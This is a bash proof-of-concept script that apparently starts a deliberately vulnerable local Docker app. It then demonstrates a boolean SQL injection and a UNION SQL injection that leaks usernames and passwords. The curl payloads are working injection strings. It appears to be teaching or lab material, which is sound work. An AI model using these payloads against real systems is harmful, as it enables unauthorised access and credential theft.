#!/usr/bin/env bash
# Starts the vulnerable app and demonstrates the two SQL injection attacks.
set -euo pipefail
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
MODULE_DIR="$(cd -- "$SCRIPT_DIR/.." && pwd)"
cd "$MODULE_DIR"

printf '\n[PoC] Starting the vulnerable application...\n'
docker compose --profile demo up --detach --build vulnerable
"$SCRIPT_DIR/wait-for-http.sh" http://127.0.0.1:8081/health 200 90
BASE=http://127.0.0.1:8081

printf '\n[PoC] 1) Normal search (name=alice):\n'
curl --silent --get "$BASE" --data-urlencode "name=alice"

printf '\n\n[PoC] 2) Boolean injection (name=%s):\n' "' OR '1'='1"
curl --silent --get "$BASE" --data-urlencode "name=' OR '1'='1"

printf '\n\n[PoC] 3) UNION injection leaking passwords (name=%s):\n' "' UNION SELECT username, password FROM users -- "
curl --silent --get "$BASE" --data-urlencode "name=' UNION SELECT username, password FROM users -- "

printf '\n\n[PoC] Note the admin password in the UNION output: the vulnerable app leaks data it must not expose.\n'
